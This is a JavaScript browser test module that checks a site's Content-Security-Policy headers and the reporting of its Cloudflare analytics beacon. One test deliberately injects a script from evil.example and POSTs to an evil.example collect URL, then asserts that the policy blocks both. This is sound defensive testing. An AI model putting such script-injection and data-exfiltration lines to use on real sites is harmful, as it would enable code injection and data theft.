import assert from "node:assert/strict";
import { cspValue } from "../deploy/headers.mjs";

const beacon = "https://static.cloudflareinsights.com/beacon.min.js";
const isBeacon = (url) => url === beacon || url.startsWith(beacon + "/");
const withoutQuery = (url) => {
  const { origin, pathname } = new URL(url);
  return origin + pathname;
};
const sent = (page, url, options) =>
  page.waitForResponse((r) => withoutQuery(r.url()) === url && r.request().method() === "POST" && r.ok(), options);

// The deployed smoke check sees the real edge script, including its SRI hash.
// Keep all other external requests subject to the normal network guard.
export function isInsightsRequest(request) {
  return request.method() === "GET" && request.resourceType() === "script" && isBeacon(withoutQuery(request.url()));
}

// Wrangler serves the real _headers but doesn't inject Web Analytics. Exercise
// both the versioned module and the unversioned defer tag. Each reports to
// this site, which is all that connect-src allows.
export async function checkInsights(page, origin) {
  const versioned = beacon + "/vtest";
  const local = (from) => `${origin}/cdn-cgi/rum/${from}`;
  await page.route(origin + "/", async (route) => {
    const response = await route.fetch();
    const tags = `<script type="module" crossorigin="anonymous" src="${versioned}"></script>
      <script defer src="${beacon}"></script>`;
    await route.fulfill({ response, body: (await response.text()).replace("</body>", tags + "</body>") });
  });
  for (const [url, from] of [
    [versioned, "module"],
    [beacon, "defer"],
  ]) {
    await page.route(url, (route) =>
      route.fulfill({
        contentType: "text/javascript",
        headers: { "Access-Control-Allow-Origin": "*" },
        body: `navigator.sendBeacon("/cdn-cgi/rum/${from}", "{}");`,
      }),
    );
    await page.route(local(from), (route) => route.fulfill({ status: 204 }));
  }
  const [response] = await Promise.all([page.goto(origin), sent(page, local("module")), sent(page, local("defer"))]);
  assert.equal(response.headers()["content-security-policy"], cspValue);
  await page.locator('[data-ready="3d"]').waitFor();
}

// On the deployed site the edge adds the tag itself. Its script has to load,
// and its report has to reach this site.
export async function checkDeployedInsights(page, origin) {
  const wait = { timeout: 20_000 };
  const [script, report] = await Promise.all([
    page.waitForResponse((r) => isBeacon(withoutQuery(r.url())), wait),
    sent(page, origin + "/cdn-cgi/rum", wait),
    page.goto(origin),
  ]);
  assert.ok(script.ok(), `the edge script answered ${script.status()}`);
  await page.locator('[data-ready="3d"]').waitFor();
  return { script: script.url(), report: report.status() };
}

// Isolate the two intentional violations from the zero-violation app checks.
export async function checkBlocked(browser, origin) {
  const page = await browser.newPage({ serviceWorkers: "block" });
  const escaped = [];
  try {
    await page.route("**/*", (route) => {
      if (new URL(route.request().url()).origin === origin) return route.continue();
      escaped.push(route.request().url());
      return route.abort();
    });
    const response = await page.goto(origin);
    assert.equal(response.headers()["content-security-policy"], cspValue);
    const violations = await page.evaluate(
      () =>
        new Promise((resolve, reject) => {
          const seen = [];
          const timeout = setTimeout(() => reject(Error("Missing CSP events: " + JSON.stringify(seen))), 5000);
          document.addEventListener("securitypolicyviolation", (e) => {
            seen.push([e.effectiveDirective, e.blockedURI, e.disposition]);
            if (seen.length === 2) {
              clearTimeout(timeout);
              resolve(seen.sort());
            }
          });
          const script = document.createElement("script");
          script.src = "https://evil.example/x.js";
          document.head.append(script);
          fetch("https://evil.example/collect", { method: "POST" }).catch(() => {});
        }),
    );
    assert.deepEqual(escaped, []);
    assert.deepEqual(violations, [
      ["connect-src", "https://evil.example/collect", "enforce"],
      ["script-src-elem", "https://evil.example/x.js", "enforce"],
    ]);
    return violations;
  } finally {
    await page.close();
  }
}
